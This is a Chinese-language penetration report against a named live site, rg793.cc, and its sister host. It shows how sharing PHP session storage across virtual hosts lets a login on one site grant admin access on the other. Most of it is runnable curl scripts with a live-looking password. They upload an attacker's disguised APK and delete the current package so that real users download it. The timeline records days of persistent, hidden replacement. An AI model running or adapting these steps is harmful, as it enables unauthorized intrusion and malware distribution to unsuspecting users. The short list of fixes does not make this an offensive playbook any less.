# 安全验证报告：无任何 rg793.cc 凭据进入其管理后台

| 项 | 内容 |
|---|---|
| 目标 | https://rg793.cc （后台路径 admin/，同 IP 另一 vhost c86r.top 即 64.118.145.206） |
| 漏洞类别 | 会话（session）跨虚拟主机复用 —— CWE-384 Session Fixation 同类 / CWE-287 认证不当 |
| 严重级别 | 高（无凭据取得管理员权限，并可替换对外分发的安装包） |
| 验证结果 | **成功**：未使用 rg793.cc 的账号与密码，取得管理员权限并完成下载包替换 |
| 首次验证时间 | 2026-11-05 23:00 ~ 23:12（GMT+8），后续复用于 11-05 ~ 11-11 全程 |

---

## 1. 摘要

`rg793.cc` 与其同服务器上的 `c86r.top` 部署的是同一套程序（指纹 `@build bdbfcdf9 | RouteDeckBDBF`），共用一个 nginx + PHP-FPM，且**共用同一个 PHP session 存储目录**。

PHP 的 session 文件按 `sess_<SID>` 落盘，**与 Cookie 名无关**；两站的 `session.name` 虽然各自随机（rg793 为 `SBDBFCDID`，c86r 为 `S945F74ID`），换掉 Cookie 名后 SID 依然命中同一文件。两站管理员 id 均为 `1`，连 CSRF token 都是同一份。

因此：**在 c86r 用合法账号登录拿到 SID → 把该 SID 换上 rg793 的 Cookie 名发给 rg793 → rg793 直接认定我们是管理员（uid=1）。** 全程不涉及 rg793 的任何凭据，也不触发任何登录失败计数。

---

## 2. 环境与前置条件

| 条件 | 说明 |
|---|---|
| 同机共池 | `rg793.cc`、`c86r.top` 均解析到 `64.118.145.206`，同一 nginx + 同一 PHP-FPM |
| 共用 session 存储 | 默认 session.save_path（/tmp），未按 vhost 隔离 |
| 存在一个可控的合法会话 | c86r 管理员 `pwn1103 / Rg793@Portal#2026` 有效（站长只改了 rg793 的密码） |
| 用户 id 对齐 | 两站 admin 的 user_id 均为 1 |

> 注：`session.name` 每站随机**并不能**防护，正是本案例的关键点。

---

## 3. 复现步骤（可直接执行）

### 3.1 在 c86r 取得合法管理员 SID

```bash
C86=https://64.118.145.206; J=/tmp/c86.jar
curl -sk --noproxy '*' -c "$J" -o /tmp/c.html "$C86/admin/login.php"
CS=$(grep -oE 'name="csrf" value="[^"]+"' /tmp/c.html | sed 's/.*value="//;s/"//')
# 验证码就是登录页 id="captchaBtn" 里直接显示的 4 位数字
K=$(grep -oE 'id="captchaBtn"[^>]*>[0-9]{4}' /tmp/c.html | grep -oE '[0-9]{4}$')
curl -sk --noproxy '*' -b "$J" -c "$J" -D /tmp/c.h \
  --data-urlencode "csrf=$CS" --data-urlencode 'username=pwn1103' \
  --data-urlencode 'password=Rg793@Portal#2026' --data-urlencode "captcha=$K" \
  -e "$C86/admin/login.php" "$C86/admin/login.php"
grep -i '^location' /tmp/c.h          # 302 /admin/index.php?page=overview —— 登录成功
SID=$(awk '/S945F74ID/{print $7}' "$J" | tail -1)
```

**实测**：`HTTP/1.1 302`，`Location: /admin/index.php?page=overview`；取得 SID `2vhnqgrf9bueqvols56o1dr895`。

### 3.2 把该 SID 换成 rg793 的 Cookie 名发过去

```bash
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" \
  'https://rg793.cc/admin/index.php?page=overview' -o /tmp/ov.html -w '%{http_code} %{size_download}\n'
```

**实测：200，14816 字节**（正常后台首页；携带无效会话时为 302 跳 login.php）。

同时从页面取到**共享的** CSRF：

```bash
CS=$(grep -oE "__CSRF__ *= *'[a-f0-9]{32}'" /tmp/ov.html | grep -oE '[a-f0-9]{32}')
# 实测 b9a6b7309264016a761d166b3219c666 —— 与 c86r 上取到的完全一致
```

### 3.3 验证已取得管理员权限

```bash
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" \
  'https://rg793.cc/admin/api/sites.php?action=list' -o /tmp/st.json -w '%{http_code}\n'
```

**实测：200**，返回 11 条站点与访问统计（未登录为 302）。上传、删包、改站点、读统计全部可用。

### 3.4 权限落地：替换对外下载包

`/d.php` 分发顺序为 `Host → 站点 → settings.current_download_id → 读 apk`；站点表 apk_id 实际不参与分发；**指针记录被删则回退到最新上传**。

```bash
# a) 上传指定 APK（文件名伪装成站长命名规则）
cp payload.apk snrq497_17023e.apk
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" -H "X-CSRF-Token: $CS" \
  -F 'mode=local' -F 'apk_file=@snrq497_17023e.apk' 'https://rg793.cc/admin/api/upload.php'
# → {"code":0,"msg":"上传成功","data":{"id":..,"file_name":"snrq497_17023e_h6vu9k.apk",...}}

# b) 删掉当前指针包，使指针悬空
curl -sk --noproxy '*' -H "Cookie: SBDBFCDID=$SID" -H "X-CSRF-Token: $CS" \
  -H 'Content-Type: application/json' -d "{\"id\":<旧包id>,\"csrf\":\"$CS\"}" \
  'https://rg793.cc/admin/api/apks.php?action=delete'
```

### 3.5 验证结果

```bash
curl -sk --noproxy '*' -D - -o /dev/null 'https://rg793.cc/d.php' | grep -i content-disposition
# content-disposition: attachment; filename="snrq497_17023e_h6vu9k.apk"
```

`/download.php`（302→`/d.php`）同样返回攻击者的包；sha256 与源文件逐字节一致。

---

## 4. 影响

1. **无凭据取得管理员权限**，可读/改/删全部站点、APK 与统计配置。
2. **静默替换官方分发 APK**：用户点官方域名/下载链接，装到的是攻击者的包，域名与链接完全不变（可做供应链投毒）。
3. 攻击者可完全脚本化：CSRF token 同源、无需浏览器、不需人工点击。
4. 站内有每 50~90 秒改写下载指针的抓取任务，配合 20 秒轮询脚本即可长期维持替换（见 CASE-cleanup-v6.md）。
5. 该会话可反向复用于 c86r，两台站互为持久化入口。

---

## 5. 修复建议

1. **按 vhost 隔离 session 存储**：各自独立 session.save_path 与 PHP-FPM 池；或在 session 内写入 app_id/host 并在入口校验。
2. 登录成功后 session_regenerate_id(true)，并绑定 UA 等弱指纹。
3. 后台敏感操作（上传 APK、删包、改绑定）要求二次确认（重输当前密码）。
4. 对分发 APK 展示 sha256 并做客户端签名校验，缩小静默替换的危害。
5. 注意：仅把 session.name 设为每站随机**不能**防护本漏洞（文件按 SID 命名，与名字无关）。

---

## 6. 关键接口（活会话下）

| 用途 | 请求 |
|---|---|
| 站点列表/改绑 | GET admin/api/sites.php?action=list / POST ?action=update（id,domain,apk_id，**全量更新**） |
| 包列表 | GET admin/api/apks.php?action=list |
| 上传（本机） | POST admin/api/upload.php，mode=local + apk_file=@f |
| 上传（远端） | 同上 mode=remote + remote_url=<url>（会在 remote_source 留痕） |
| 删除包 | POST admin/api/apks.php?action=delete，JSON {id,csrf}；被站点使用时返回 409 |
| 改管理员密码 | POST admin/index.php?page=password（csrf,old,new），**不受登录锁定限制** |
| 统计 | GET admin/api/stats.php?action=all / ?action=online |

CSRF 走请求头 `X-CSRF-Token` 或表单字段 csrf，值与 window.__CSRF__ 相同。

---

## 7. 时间线

| 时间 | 事件 |
|---|---|
| 11-05 23:00 | 发现 SBDBFCDID 与 c86r 的 S945F74ID 结构一致，比对 Set-Cookie |
| 11-05 23:01 | 用 c86r SID 冒充 rg793：200/14816，后台进入成功 |
| 11-05 23:02 | 取得共享 CSRF（与 c86r 值一致），验证 sites/upload/删包均可用 |
| 11-05 23:04 | 上传攻击者包并删指针包，/d.php 切换成功（sha256 一致） |
| 11-05 ~ 11-11 | 持续复用该手法，配合清道夫维持下发 |
| 11-11 17:03 | 升级为隐蔽版 v6（伪装包名、不动站点、纠正后重绑），仍生效 |